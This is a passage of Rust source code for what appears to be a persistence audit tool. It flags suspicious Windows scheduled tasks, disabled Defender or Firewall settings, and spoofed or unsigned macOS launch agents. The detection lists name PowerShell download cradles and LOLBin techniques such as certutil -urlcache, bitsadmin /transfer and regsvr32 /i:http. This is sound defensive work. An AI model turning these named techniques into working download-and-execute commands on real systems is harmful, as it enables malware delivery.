        current_tag = tag;
      }
      Ok(Event::Empty(e)) => {
        let tag = String::from_utf8_lossy(e.local_name().as_ref()).to_string();
        if tag == "Tasks" || tag == "Task" {
          saw_xml_root = true;
        }
      }
      Ok(Event::End(e)) => {
        let tag = String::from_utf8_lossy(e.local_name().as_ref()).to_string();
        match tag.as_str() {
          "Exec" if in_task => {
            in_exec = false;
            if !command.is_empty() && tasks.len() < max_tasks {
              let resolved_name = override_task_name
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(ToString::to_string)
                .or_else(|| uri.clone())
                .or_else(|| pending_comment_name.clone())
                .unwrap_or_else(|| r"\Unknown".to_string());
              let task_to_run = if arguments.is_empty() {
                command.clone()
              } else {
                format!("{command} {arguments}")
              };
              let dedup_key = format!("{resolved_name}\0{task_to_run}");
              if seen.insert(dedup_key) {
                tasks.push(ScheduledTaskEntry {
                  task_name: resolved_name,
                  status: if enabled { "Ready" } else { "Disabled" }.to_string(),
                  task_to_run,
                  author: author.clone(),
                });
              }
            }
            command.clear();
            arguments.clear();
          }
          "Settings" if in_task => in_settings = false,
          "RegistrationInfo" if in_task => in_reg_info = false,
          "Task" => {
            in_task = false;
            in_exec = false;
            in_settings = false;
            in_reg_info = false;
            pending_comment_name = None;
            if tasks.len() >= max_tasks {
              return Ok(tasks);
            }
          }
          "Tasks" => {
            in_tasks = false;
          }
          _ => {}
        }
        current_tag.clear();
      }
      Ok(Event::Text(e)) if in_task => {
        let text = e
          .unescape()
          .map_err(|err| format!("failed to unescape task XML text: {err}"))?
          .trim()
          .to_string();
        if text.is_empty() {
          continue;
        }
        if in_exec && current_tag == "Command" && command.is_empty() {
          command = text;
        } else if in_exec && current_tag == "Arguments" && arguments.is_empty() {
          arguments = text;
        } else if in_reg_info && current_tag == "URI" && uri.is_none() {
          uri = Some(text);
        } else if in_reg_info && current_tag == "Author" && author.is_none() {
          author = Some(text);
        } else if in_settings && current_tag == "Enabled" && text.eq_ignore_ascii_case("false") {
          enabled = false;
        }
      }
      Ok(Event::Eof) => break,
      Err(err) => return Err(format!("malformed scheduled task XML: {err}")),
      _ => {}
    }
  }

  if !saw_xml_root || in_task || in_tasks {
    return Err("truncated or non-Task-Scheduler XML input".into());
  }

  Ok(tasks)
}

/// Returns `true` if a command line references `powershell`, `powershell.exe`,
/// `pwsh`, or `pwsh.exe`.
fn command_invokes_powershell(cmd: &str) -> bool {
  let normalized = cmd.replace('/', "\\").to_ascii_lowercase();
  normalized.split_whitespace().any(|tok| {
    let clean = tok.trim_matches(|c| c == '"' || c == '\'');
    let base = clean.rsplit('\\').next().unwrap_or(clean);
    matches!(base, "powershell" | "powershell.exe" | "pwsh" | "pwsh.exe")
  })
}

/// Returns `true` if a PowerShell command line passes an `-EncodedCommand`
/// flag (including PowerShell's official unambiguous prefixes `-e`, `-en`,
/// `-enc`..`-encodedcommand`, and `-ec`, with either `-` or `/`), without
/// false-positiving on unrelated flags such as `-Encoding` or `-ErrorAction`.
pub fn has_encoded_powershell_command(cmd: &str) -> bool {
  if !command_invokes_powershell(cmd) {
    return false;
  }

  for token in cmd.split_whitespace() {
    let clean = token.trim_matches(|c| c == '"' || c == '\'');
    let Some(flag) = clean.strip_prefix('-').or_else(|| clean.strip_prefix('/')) else {
      continue;
    };
    let lower = flag.to_ascii_lowercase();
    if lower == "ec" || (!lower.is_empty() && "encodedcommand".starts_with(&lower)) {
      return true;
    }
  }
  false
}

/// Returns `true` if a PowerShell command line combines hidden-window or
/// non-interactive stealth flags with a network download or in-memory
/// execution cradle.
pub fn has_hidden_powershell_download_cradle(cmd: &str) -> bool {
  if !command_invokes_powershell(cmd) {
    return false;
  }

  let lower = cmd.to_ascii_lowercase();
  let tokens: Vec<String> = lower
    .split_whitespace()
    .map(|t| t.trim_matches(|c| c == '"' || c == '\'').to_string())
    .collect();

  let has_hidden_window = tokens.windows(2).any(|w| {
    let flag = w[0].trim_start_matches(['-', '/']);
    let val = w[1].as_str();
    !flag.is_empty()
      && "windowstyle".starts_with(flag)
      && (val == "hidden" || val == "h" || val == "1")
  });

  let has_cradle = [
    "downloadstring",
    "downloadfile",
    "invoke-webrequest",
    "invoke-restmethod",
    "invoke-expression",
    "frombase64string",
    "net.webclient",
    "start-bitstransfer",
  ]
  .iter()
  .any(|needle| lower.contains(needle))
    || tokens
      .iter()
      .any(|t| matches!(t.as_str(), "iex" | "iwr" | "irm"));

  has_hidden_window && has_cradle
}

/// Returns `true` if a Scheduled Task invokes a known LOLBin download or Temp
/// script execution cradle (`mshta http...`, `certutil -urlcache`,
/// `bitsadmin /transfer`, `regsvr32 /i:http`, or `wscript`/`cscript` from Temp).
pub fn has_suspicious_lolbin_cradle(cmd: &str) -> bool {
  let lower = cmd.replace('/', "\\").to_ascii_lowercase();
  let raw_lower = cmd.to_ascii_lowercase();

  let is_mshta_remote = (raw_lower.contains("mshta") || lower.contains("mshta.exe"))
    && (raw_lower.contains("http://")
      || raw_lower.contains("https://")
      || raw_lower.contains("javascript:")
      || raw_lower.contains("vbscript:"));

  let is_certutil_dl = raw_lower.contains("certutil")
    && (raw_lower.contains("-urlcache") || raw_lower.contains("/urlcache"));

  let is_bitsadmin_dl = raw_lower.contains("bitsadmin")
    && (raw_lower.contains("/transfer") || raw_lower.contains("-transfer"));

  let is_regsvr32_remote = raw_lower.contains("regsvr32")
    && (raw_lower.contains("/i:http") || raw_lower.contains("-i:http"));

  let is_temp_script_host = (raw_lower.contains("wscript") || raw_lower.contains("cscript"))
    && is_windows_temp_run_command(cmd);

  is_mshta_remote || is_certutil_dl || is_bitsadmin_dl || is_regsvr32_remote || is_temp_script_host
}

/// Returns `true` if a non-Microsoft / non-official-updater Scheduled Task
/// periodically launches a browser executable to an external URL **with**
/// browser-hijack or adware/popup traits (eligible for reversible quarantine
/// rather than active-malware AV escalation).
pub fn is_annoyware_browser_popup_task(task: &ScheduledTaskEntry) -> bool {
  if task.status.eq_ignore_ascii_case("disabled") {
    return false;
  }
  let name_lc = task.task_name.to_ascii_lowercase();
  if name_lc.starts_with(r"\microsoft\")
    || name_lc.contains("googleupdatetask")
    || name_lc.contains("microsoftedgeupdatetask")
    || name_lc.contains("bravesoftwareupdatetask")
    || name_lc.contains("operascheduled")
    || name_lc.contains(r"\mozilla\firefox default browser agent")
    || name_lc.contains("mozilla")
  {
    return false;
  }

  const BROWSER_EXES: &[&str] = &[
    "chrome.exe",
    "msedge.exe",
    "firefox.exe",
    "iexplore.exe",
    "brave.exe",
    "opera.exe",
    "vivaldi.exe",
  ];
  const WRAPPER_EXES: &[&str] = &[
    "cmd",
    "cmd.exe",
    "powershell",
    "powershell.exe",
    "pwsh",
    "pwsh.exe",
    "wscript",
    "wscript.exe",
    "cscript",
    "cscript.exe",
    "mshta",
    "mshta.exe",
  ];

  let cmd_lc = task.task_to_run.to_ascii_lowercase();
  let target_path = extract_target_path(&task.task_to_run);
  let primary_exe_base = target_path
    .replace('/', "\\")
    .rsplit('\\')
    .next()
    .unwrap_or("")
    .to_ascii_lowercase();

  let primary_is_browser = BROWSER_EXES.iter().any(|&b| primary_exe_base == b);
  let uses_wrapper = WRAPPER_EXES.iter().any(|&w| primary_exe_base == w)
    && BROWSER_EXES.iter().any(|&b| cmd_lc.contains(b));

  if !primary_is_browser && !uses_wrapper {
    return false;
  }

  let external_urls: Vec<&str> = cmd_lc
    .split_whitespace()
    .map(|tok| tok.trim_matches(|c| matches!(c, '"' | '\'' | ',' | ';')))
    .filter_map(|tok| {
      tok
        .find("http://")
        .or_else(|| tok.find("https://"))
        .map(|pos| &tok[pos..])
    })
    .filter(|url| {
      let host = url
        .trim_start_matches("https://")
        .trim_start_matches("http://")
        .split(['/', ':', '?'])
        .next()
        .unwrap_or("");
      !matches!(host, "" | "localhost" | "127.0.0.1" | "[::1]")
    })
    .collect();

  if external_urls.is_empty() {
    return false;
  }

  let has_hijack_flags = [
    "--kiosk",
    "--app=",
    "--new-window",
    "--load-extension",
    "--disable-web-security",
    "--proxy-server",
  ]
  .iter()
  .any(|flag| cmd_lc.contains(flag));

  let untrusted_launcher_path = uses_wrapper
    || [
      r"\temp\",
      "%temp%",
      r"\appdata\",
      r"\users\public\",
      r"\programdata\",
    ]
    .iter()
    .any(|dir| cmd_lc.contains(dir));

  let has_unencrypted_or_ip_url = external_urls.iter().any(|url| {
    if url.starts_with("http://") {
      return true;
    }
    let host = url
      .trim_start_matches("https://")
      .split(['/', ':', '?'])
      .next()
      .unwrap_or("");
    host.parse::<std::net::Ipv4Addr>().is_ok()
  });

  let has_adware_keywords = [
    "popup",
    "pop-up",
    "adware",
    "deals",
    "promo",
    "coupon",
    "offer",
    "sweepstake",
    "casino",
    "toolbar",
    "hijack",
    "redirect",
    "clickid",
    "aff_id",
    "subid",
    "dailydeals",
  ]
  .iter()
  .any(|kw| name_lc.contains(kw) || external_urls.iter().any(|u| u.contains(kw)));

  has_hijack_flags || untrusted_launcher_path || has_unencrypted_or_ip_url || has_adware_keywords
}

/// Analyze Windows Scheduled Tasks for active malware cradles (encoded
/// PowerShell, hidden download cradles, LOLBins -> `AvEdrRequired` emitting
/// `schtask:powershell:-encodedcommand`) and annoyware/PUP periodic browser
/// popup launchers (`ReversibleQuarantine`).
pub fn analyze_scheduled_tasks(
  tasks: &[ScheduledTaskEntry],
  config: &PersistenceAuditConfig,
) -> Vec<PersistenceFinding> {
  let mut malware_hits = Vec::new();
  let mut pup_popup_hits = Vec::new();

  for task in tasks {
    if task.status.eq_ignore_ascii_case("disabled") {
      continue;
    }
    if has_encoded_powershell_command(&task.task_to_run)
      || has_hidden_powershell_download_cradle(&task.task_to_run)
      || has_suspicious_lolbin_cradle(&task.task_to_run)
    {
      malware_hits.push(format!("{}: {}", task.task_name, task.task_to_run));
    } else if is_annoyware_browser_popup_task(task) {
      pup_popup_hits.push(format!("{}: {}", task.task_name, task.task_to_run));
    }
  }

  let mut findings = Vec::new();

  if !malware_hits.is_empty() {
    findings.push(PersistenceFinding {
      id: "persistence-windows-encoded-powershell-schtask".into(),
      title: "Suspicious scheduled task executes obfuscated PowerShell or download cradle".into(),
      description: format!(
        "Detected {} enabled Windows Scheduled Task(s) launching encoded PowerShell, hidden download cradles, or LOLBin remote payloads. Escalate to Microsoft Defender Deep/Offline Scan or dedicated AV/EDR; do not silently auto-clean active malware.",
        malware_hits.len()
      ),
      severity: 0,
      category: "malware".into(),
      indicator: Some(INDICATOR_SCHTASK_ENCODED_POWERSHELL.into()),
      escalation: RemediationDisposition::AvEdrRequired,
      fix_package_id: Some("com.justfixit.security.defender-deep-scan".into()),
      details: malware_hits
        .into_iter()
        .take(config.max_evidence_items)
        .collect(),
    });
  }

  if !pup_popup_hits.is_empty() {
    findings.push(PersistenceFinding {
      id: "persistence-windows-pup-browser-schtask".into(),
      title: "Unwanted scheduled task launches browser URL popups".into(),
      description: format!(
        "Detected {} scheduled task(s) periodically launching a web browser directly to an external URL. Eligible for reversible disable-before-delete quarantine after user consent.",
        pup_popup_hits.len()
      ),
      severity: 1,
      category: "startup".into(),
      indicator: None,
      escalation: RemediationDisposition::ReversibleQuarantine,
      fix_package_id: None,
      details: pup_popup_hits
        .into_iter()
        .take(config.max_evidence_items)
        .collect(),
    });
  }

  findings
}

/// Snapshot of Windows Defender, SmartScreen, and Firewall state queried
/// natively via read-only Registry and Service Control Manager APIs.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
#[allow(clippy::struct_excessive_bools)]
pub struct WindowsSecurityControlsState {
  /// Win32 `Start` value of `HKLM\SYSTEM\CurrentControlSet\Services\WinDefend`
  /// (`4` = `SERVICE_DISABLED`).
  pub windefend_start_type: Option<u32>,
  /// Whether `WinDefend` is currently running according to SCM.
  pub windefend_running: Option<bool>,
  /// `true` when `DisableAntiSpyware == 1` or `DisableRealtimeMonitoring == 1`.
  pub windefend_policy_disabled: bool,
  /// Value of `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\SmartScreenEnabled`.
  pub smartscreen_enabled: Option<String>,
  /// `true` when `HKLM\SOFTWARE\Policies\Microsoft\Windows\System\EnableSmartScreen == 0`.
  pub smartscreen_policy_disabled: bool,
  /// Windows Firewall Domain profile `EnableFirewall` (`Some(false)` when `0`).
  pub firewall_domain_enabled: Option<bool>,
  /// Windows Firewall Private/Standard profile `EnableFirewall` (`Some(false)` when `0`).
  pub firewall_private_enabled: Option<bool>,
  /// Windows Firewall Public profile `EnableFirewall` (`Some(false)` when `0`).
  pub firewall_public_enabled: Option<bool>,
  /// `true` when enterprise MDM enrollment is present (prevents false
  /// positives when corporate IT intentionally replaces Defender/Firewall with
  /// a third-party enterprise EDR).
  pub enterprise_mdm_managed: bool,
}

/// Analyze Windows Defender (`WinDefend`), SmartScreen, and Windows Firewall
/// state for tampering without enterprise MDM management.
///
/// False-positive guardrails:
/// - `service:WinDefend:disabled` triggers ONLY when `WinDefend` is explicitly
///   `SERVICE_DISABLED` (`Start=4`) or Defender disable policies
///   (`DisableAntiSpyware=1` / `DisableRealtimeMonitoring=1`) are set — NOT
///   merely when `WinDefend` is stopped (which is normal under third-party AV
///   or passive/on-demand Defender mode).
/// - `security:smartscreen_or_firewall_disabled` triggers ONLY when SmartScreen
///   is explicitly disabled OR ALL THREE Windows Firewall profiles (`Domain`,
///   `Private`/`Standard`, and `Public`) are disabled on an unmanaged host.
///
/// Emits:
/// - `service:WinDefend:disabled` (`RemediationDisposition::AvEdrRequired`)
/// - `security:smartscreen_or_firewall_disabled` (`RemediationDisposition::AvEdrRequired`)
pub fn analyze_windows_security_controls(
  state: &WindowsSecurityControlsState,
) -> Vec<PersistenceFinding> {
  if state.enterprise_mdm_managed {
    return Vec::new();
  }

  let mut findings = Vec::new();

  let mut defender_reasons = Vec::new();
  if state.windefend_start_type == Some(WIN32_SERVICE_DISABLED) {
    defender_reasons.push("WinDefend service Start=4 (SERVICE_DISABLED)".to_string());
  }
  if state.windefend_policy_disabled {
    defender_reasons.push(
      "Windows Defender policy sets DisableAntiSpyware=1 or DisableRealtimeMonitoring=1"
        .to_string(),
    );
  }

  if !defender_reasons.is_empty() {
    findings.push(PersistenceFinding {
      id: "persistence-windows-defender-disabled".into(),
      title: "Windows Defender antivirus protection is disabled".into(),
      description: "Windows Defender (WinDefend) is explicitly disabled by service configuration or policy without enterprise MDM management. Active malware frequently disables Defender; escalate to com.microsoft.defender.repair or Windows Defender Offline Scan.".into(),
      severity: 0,
      category: "malware".into(),
      indicator: Some(INDICATOR_WINDEFEND_DISABLED.into()),
      escalation: RemediationDisposition::AvEdrRequired,
      fix_package_id: Some("com.microsoft.defender.repair".into()),
      details: defender_reasons,
    });
  }

  let mut control_reasons = Vec::new();
  if state
    .smartscreen_enabled
    .as_deref()
    .is_some_and(|v| v.trim().eq_ignore_ascii_case("off"))
  {
    control_reasons.push("SmartScreen disabled (SmartScreenEnabled=Off)".to_string());
  }
  if state.smartscreen_policy_disabled {
    control_reasons.push("SmartScreen policy disabled (EnableSmartScreen=0)".to_string());
  }
  let all_firewall_profiles_disabled = state.firewall_domain_enabled == Some(false)
    && state.firewall_private_enabled == Some(false)
    && state.firewall_public_enabled == Some(false);
  if all_firewall_profiles_disabled {
    control_reasons.push(
      "All three Windows Firewall profiles (Domain, Private/Standard, Public) are disabled (EnableFirewall=0)"
        .to_string(),
    );
  }

  if !control_reasons.is_empty() {
    findings.push(PersistenceFinding {
      id: "persistence-windows-smartscreen-firewall-disabled".into(),
      title: "Windows SmartScreen or Firewall is disabled".into(),
      description: "Windows SmartScreen or all Windows Firewall profiles are disabled without enterprise MDM policy. Escalate for security review and restore baseline protections.".into(),
      severity: 0,
      category: "malware".into(),
      indicator: Some(INDICATOR_SMARTSCREEN_OR_FIREWALL_DISABLED.into()),
      escalation: RemediationDisposition::AvEdrRequired,
      fix_package_id: Some("com.justfixit.security.firewall-and-smartscreen.restore".into()),
      details: control_reasons,
    });
  }

  findings
}

// ---------------------------------------------------------------------------
// 3. macOS LaunchAgent / LaunchDaemon Spoofed-Label & CodeSign Audit
// ---------------------------------------------------------------------------

/// Parsed top-level fields from a macOS `launchd` XML `.plist`.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct LaunchdPlist {
  /// Top-level `<key>Label</key>` value.
  pub label: Option<String>,
  /// Top-level `<key>Program</key>` value.
  pub program: Option<String>,
  /// Top-level `<key>ProgramArguments</key>` array values.
  pub program_arguments: Vec<String>,
  /// `true` when top-level `<key>Disabled</key><true/>` is present.
  pub disabled: bool,
  /// `true` when top-level `<key>RunAtLoad</key><true/>` is present.
  pub run_at_load: bool,
  /// `true` when top-level `<key>KeepAlive</key><true/>` is present.
  pub keep_alive: bool,
}

impl LaunchdPlist {
  /// Resolve the primary executable path launched by this `launchd` job
  /// (`Program` if present and non-empty, otherwise the first element of
  /// `ProgramArguments`).
  pub fn target_executable(&self) -> Option<&str> {
    if let Some(prog) = self
      .program
      .as_deref()
      .map(str::trim)
      .filter(|s| !s.is_empty())
    {
      return Some(prog);
    }
    self
      .program_arguments
      .first()
      .map(String::as_str)
      .map(str::trim)
      .filter(|s| !s.is_empty())
  }
}

/// Parse an XML `launchd` `.plist` into [`LaunchdPlist`] using `quick-xml`.
///
/// Tracks `<dict>` nesting depth so nested dictionaries (such as
/// `EnvironmentVariables` or `Sockets`) cannot clobber top-level `Label`,
/// `Program`, `ProgramArguments`, or `Disabled` keys.
///
/// # Errors
/// Returns an error on empty, binary (`bplist00`), or malformed XML input.
pub fn parse_launchd_plist(xml: &str) -> Result<LaunchdPlist, String> {
  let trimmed = xml.trim_start_matches('\u{feff}').trim();
  if trimmed.is_empty() {
    return Err("empty plist content".into());
  }
  if trimmed.starts_with("bplist") {
    return Err("binary plist format not parsed by XML reader".into());
  }

  let mut reader = Reader::from_str(trimmed);
  reader.config_mut().trim_text(true);

  let mut plist = LaunchdPlist::default();
  let mut dict_depth: usize = 0;
  let mut array_depth: usize = 0;
  let mut current_key: Option<String> = None;
  let mut reading_key = false;
  let mut reading_string = false;
  let mut saw_root_dict = false;

  loop {
    match reader.read_event() {
      Ok(Event::Start(e)) => {
        let tag = String::from_utf8_lossy(e.local_name().as_ref()).to_string();
        match tag.as_str() {
          "dict" => {
            dict_depth += 1;
            if dict_depth == 1 {
              saw_root_dict = true;
            }
          }
          "array" => {
            array_depth += 1;
          }
          "key" if dict_depth == 1 && array_depth == 0 => {
            reading_key = true;
            current_key = Some(String::new());
          }
          "string" if dict_depth == 1 => {
            reading_string = true;
          }
          _ => {}
        }
      }
      Ok(Event::Empty(e)) => {
        let tag = String::from_utf8_lossy(e.local_name().as_ref()).to_string();
        if dict_depth == 1 && array_depth == 0 {
          if let Some(key) = current_key.as_deref() {
            match (key, tag.as_str()) {
              ("Disabled", "true") => plist.disabled = true,
              ("Disabled", "false") => plist.disabled = false,
              ("RunAtLoad", "true") => plist.run_at_load = true,
              ("KeepAlive", "true") => plist.keep_alive = true,
              _ => {}
            }
          }
          current_key = None;
        }
      }
      Ok(Event::End(e)) => {
        let tag = String::from_utf8_lossy(e.local_name().as_ref()).to_string();
        match tag.as_str() {
          "dict" => {
            if dict_depth == 2 {
              // Finished a nested dict value for a top-level key.
              current_key = None;
            }
            dict_depth = dict_depth.saturating_sub(1);
          }
          "array" => {
            if dict_depth == 1 && array_depth == 1 {
              current_key = None;
            }
            array_depth = array_depth.saturating_sub(1);
          }
          "key" => {
            reading_key = false;
          }
          "string" => {
            reading_string = false;
            if dict_depth == 1 && array_depth == 0 {
              current_key = None;
            }
          }
          _ => {}
        }
      }
      Ok(Event::Text(e)) => {
        let text = e
          .unescape()
          .map_err(|err| format!("failed to unescape plist XML text: {err}"))?
          .trim()
          .to_string();
        if reading_key && dict_depth == 1 && array_depth == 0 {
          current_key = Some(text);
        } else if reading_string && dict_depth == 1 {
          if let Some(key) = current_key.as_deref() {
            match (key, array_depth) {
              ("Label", 0) => plist.label = Some(text),
              ("Program", 0) => plist.program = Some(text),
              ("ProgramArguments", 1) => plist.program_arguments.push(text),
              _ => {}
            }
          }
        }
      }
      Ok(Event::Eof) => break,
      Err(err) => return Err(format!("malformed plist XML: {err}")),
      _ => {}
    }
  }

  if !saw_root_dict {
    return Err("plist missing root <dict>".into());
  }
  Ok(plist)
}

/// Code-signature verification summary parsed from `/usr/bin/codesign` output.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct CodeSignStatus {
  /// `true` when `codesign --verify --strict` exited with status `0`.
  pub signature_valid: bool,
  /// `true` when `codesign -dvv` reported `Signature=adhoc`.
  pub is_adhoc: bool,
  /// `true` when the executable carries a verified Apple OS signing chain
  /// (`Software Signing` / `Apple Code Signing Certification Authority` +
  /// `Apple Root CA`) without a third-party `TeamIdentifier`.
  pub is_apple_signed: bool,
  /// Third-party Developer ID / Team ID (`TeamIdentifier=...`), if present.
  pub team_identifier: Option<String>,
  /// Signing authority chain reported by `codesign -dvv`.
  pub authorities: Vec<String>,
}

/// Parse `/usr/bin/codesign --verify --strict` exit status and
/// `/usr/bin/codesign -dvv` stderr output into [`CodeSignStatus`].
pub fn parse_codesign_details(verify_ok: bool, details_stderr: &str) -> CodeSignStatus {
  let mut is_adhoc = false;
  let mut team_identifier = None;
  let mut authorities = Vec::new();

  for raw_line in details_stderr.lines() {
    let line = raw_line.trim();
    if let Some(sig) = line.strip_prefix("Signature=") {
      if sig.trim().eq_ignore_ascii_case("adhoc") {
        is_adhoc = true;
      }
    } else if let Some(team) = line.strip_prefix("TeamIdentifier=") {
      let val = team.trim();
      if !val.is_empty() && !val.eq_ignore_ascii_case("not set") {
        team_identifier = Some(val.to_string());
      }
    } else if let Some(auth) = line.strip_prefix("Authority=") {
      let val = auth.trim();
      if !val.is_empty() {
        authorities.push(val.to_string());
      }
    }
  }

  // Genuine Apple platform binaries chain to Apple Root CA via Software
  // Signing / Apple Code Signing Certification Authority and do not carry a
  // third-party Developer ID TeamIdentifier.
  let has_apple_root = authorities.iter().any(|a| a == "Apple Root CA");
  let has_apple_leaf = authorities
    .iter()
    .any(|a| a == "Software Signing" || a == "Apple Code Signing Certification Authority");
  let is_apple_signed =
    verify_ok && !is_adhoc && team_identifier.is_none() && has_apple_root && has_apple_leaf;

  CodeSignStatus {
    signature_valid: verify_ok,
    is_adhoc,
    is_apple_signed,
    team_identifier,
    authorities,
  }
}

/// Combined metadata for an audited macOS LaunchAgent or LaunchDaemon item.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct MacOsLaunchItem {
  /// Full path to the `.plist` file.
  pub plist_path: String,
  /// Effective `launchd` label (from `<key>Label</key>` or plist filename stem).
  pub label: String,
  /// Resolved executable path targeted by the job.
  pub executable_path: String,
  /// `true` if the plist has `<key>Disabled</key><true/>`.
  pub disabled: bool,
  /// Parsed code-signature verification state of `executable_path`.
  pub codesign: CodeSignStatus,
}

/// Returns `true` when `item` claims a `com.apple.*` label while pointing to
/// an executable that is NOT validly Apple-signed (classic Objective-See
/// KnockKnock masquerading heuristic).
///
/// Genuine Apple-signed binaries launched from `/Library/Apple/...` or
/// `/Library/LaunchDaemons/` (valid Apple Software Signing -> Apple Root CA
/// chain) are NOT flagged, preventing false positives on healthy Macs.
pub fn is_spoofed_apple_launch_item(item: &MacOsLaunchItem) -> bool {
  if item.disabled {
    return false;
  }
  if !item.label.to_ascii_lowercase().starts_with("com.apple.") {
    return false;
  }
  !item.codesign.is_apple_signed || !item.codesign.signature_valid
}

/// File header classification for a macOS LaunchAgent / LaunchDaemon target.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum MacOsExecutableKind {
  /// 32-bit, 64-bit, or universal/fat Mach-O binary magic header.
  MachO,
  /// Script beginning with `#!` shebang.
  ShebangScript,
  /// Any other readable non-Mach-O, non-shebang file header.
  Other,
}

/// Classify the leading magic bytes of a macOS launchd executable.
pub fn classify_macos_executable_magic(header: &[u8]) -> MacOsExecutableKind {
  if header.starts_with(b"#!") {
    return MacOsExecutableKind::ShebangScript;
  }
  if header.len() >= 4 {
    let magic = [header[0], header[1], header[2], header[3]];
    if matches!(
      magic,
      [0xfe, 0xed, 0xfa, 0xce | 0xcf]
        | [0xce | 0xcf, 0xfa, 0xed, 0xfe]
        | [0xca, 0xfe, 0xba, 0xbe | 0xbf]
        | [0xbe | 0xbf, 0xba, 0xfe, 0xca]
    ) {
      return MacOsExecutableKind::MachO;
    }
  }
  MacOsExecutableKind::Other
}

/// Safely inspect up to 4 leading bytes of `path` (without following symlinks)
/// to distinguish Mach-O binaries from `#!` shebang scripts. Returns `None` if
/// the path is missing, non-regular, or unreadable.
fn inspect_macos_executable_kind(path: &Path) -> Option<MacOsExecutableKind> {
  let meta = std::fs::symlink_metadata(path).ok()?;
  if !meta.file_type().is_file() {
    return None;
  }
  #[cfg(unix)]
  let file = {
    use std::os::unix::fs::OpenOptionsExt;
    std::fs::OpenOptions::new()
      .read(true)
      .custom_flags(libc::O_NOFOLLOW)
      .open(path)
      .ok()?
  };
  #[cfg(not(unix))]
  let file = File::open(path).ok()?;

  let mut buf = [0u8; 4];
  let mut total = 0usize;
  let mut reader = file.take(4);
  while total < buf.len() {
    match reader.read(&mut buf[total..]) {
      Ok(0) => break,
      Ok(n) => total += n,
      Err(_) => return None,
    }
  }
  Some(classify_macos_executable_magic(&buf[..total]))
}

/// Legitimate XDG/developer toolchain dot-directories permitted as parent path
/// segments for macOS LaunchAgents/LaunchDaemons without triggering hidden
/// dot-directory malware escalation.
const ALLOWED_MACOS_DEV_DOT_DIRS: &[&str] = &[
  ".local",
  ".cargo",
  ".rustup",
  ".nvm",
  ".pyenv",
  ".rbenv",
  ".sdkman",
  ".asdf",
  ".mise",
  ".volta",
  ".fnm",
  ".bun",
  ".deno",
  ".nix-profile",
  ".conda",
  ".goenv",
  ".jenv",
  ".nodenv",
];

/// Valid ad-hoc signed Homebrew and package-manager/developer prefixes
/// allowlisted when the LaunchAgent/LaunchDaemon does NOT claim `com.apple.*`.
const ALLOWED_MACOS_ADHOC_PREFIXES: &[&str] = &[
  "/opt/homebrew/",
  "/usr/local/cellar/",
  "/usr/local/opt/",
  "/usr/local/bin/",
  "/nix/store/",
  "/opt/local/",
];

/// Returns `true` if `executable_path` contains a `..` traversal segment, a
/// hidden dotfile executable name, or any dot-directory segment outside
/// [`ALLOWED_MACOS_DEV_DOT_DIRS`].
pub fn has_suspicious_macos_dot_segment(executable_path: &str) -> bool {
  let segments: Vec<&str> = executable_path
    .split('/')
    .filter(|seg| !seg.is_empty())
    .collect();
  for (idx, seg) in segments.iter().enumerate() {
    if *seg == ".." {
      return true;
    }
    if *seg == "." {
      continue;
    }
    if seg.starts_with('.') {
      let is_last = idx + 1 == segments.len();
      if is_last {
        return true;
      }
      let seg_lc = seg.to_ascii_lowercase();
      if !ALLOWED_MACOS_DEV_DOT_DIRS.contains(&seg_lc.as_str()) {
        return true;
      }
    }
  }
  false
}

/// Returns `true` when `item` is a valid ad-hoc signed binary inside a
/// recognized Homebrew/dev-root prefix that does NOT claim a `com.apple.*`
/// label and has no suspicious dot-segments or path traversal.
pub fn is_allowlisted_macos_adhoc_binary(item: &MacOsLaunchItem) -> bool {
  if item.disabled {
    return false;
  }
  if item.label.to_ascii_lowercase().starts_with("com.apple.") {
    return false;
  }
  if !item.codesign.signature_valid || !item.codesign.is_adhoc {
    return false;
  }
  if has_suspicious_macos_dot_segment(&item.executable_path) {
    return false;
  }
  let exe_lc = item.executable_path.to_ascii_lowercase();
  ALLOWED_MACOS_ADHOC_PREFIXES
    .iter()
    .any(|prefix| exe_lc.starts_with(prefix))
}

/// Returns `true` when an unsigned/invalid macOS launch item represents a
/// high-risk active-malware indicator (tampered code signature seal or
/// executable staged in `/tmp`, `/private/tmp`, `/var/tmp`, `/Users/Shared`,
/// `/Temp/`, or a hidden malicious dot-directory) rather than an ordinary
/// unsigned user LaunchAgent or benign `#!` script.
fn is_high_risk_macos_unsigned_item_with_kind(
  item: &MacOsLaunchItem,
  exe_kind: Option<MacOsExecutableKind>,
) -> bool {
  let exe_lc = item.executable_path.to_ascii_lowercase();
  let in_suspicious_path = exe_lc.starts_with("/tmp/")
    || exe_lc.starts_with("/private/tmp/")
    || exe_lc.starts_with("/var/tmp/")
    || exe_lc.starts_with("/users/shared/")
    || exe_lc.contains("/temp/")
    || has_suspicious_macos_dot_segment(&item.executable_path);
  // Non-adhoc binary with existing authorities that FAILED strict verification
  // indicates a tampered/broken code signature seal.
  let tampered_seal = !item.codesign.signature_valid
    && !item.codesign.is_adhoc
    && !item.codesign.authorities.is_empty();

  // Inspect Mach-O magic vs `#!` shebang script before flagging unsigned binaries:
  // a `#!` script in a normal (non-suspicious) path without a tampered seal is
  // not a high-risk unsigned binary.
  if exe_kind == Some(MacOsExecutableKind::ShebangScript) && !in_suspicious_path && !tampered_seal {
    return false;
  }

  in_suspicious_path || tampered_seal
}

#[cfg_attr(not(test), allow(dead_code))]
fn is_high_risk_macos_unsigned_item(item: &MacOsLaunchItem) -> bool {
  let kind = inspect_macos_executable_kind(Path::new(&item.executable_path));
  is_high_risk_macos_unsigned_item_with_kind(item, kind)
}

/// Analyze audited macOS LaunchAgent and LaunchDaemon items for spoofed
/// `com.apple.*` labels and unsigned/ad-hoc/invalid-signature executables.
///
/// Always emits the canonical indicator `macos:unsigned_launchagent_detected`
/// while enforcing the remediation boundary:
/// - Spoofed `com.apple.*` labels (non-Apple-signed binary), tampered code
///   seals, or temp/shared/hidden binaries ->
///   `RemediationDisposition::AvEdrRequired`
/// - Ordinary unsigned/ad-hoc Mach-O LaunchAgents or LaunchDaemons (excluding
///   allowlisted Homebrew/dev-root ad-hoc binaries and benign `#!` scripts) ->
///   `RemediationDisposition::ReversibleQuarantine`
pub fn analyze_macos_launch_items(
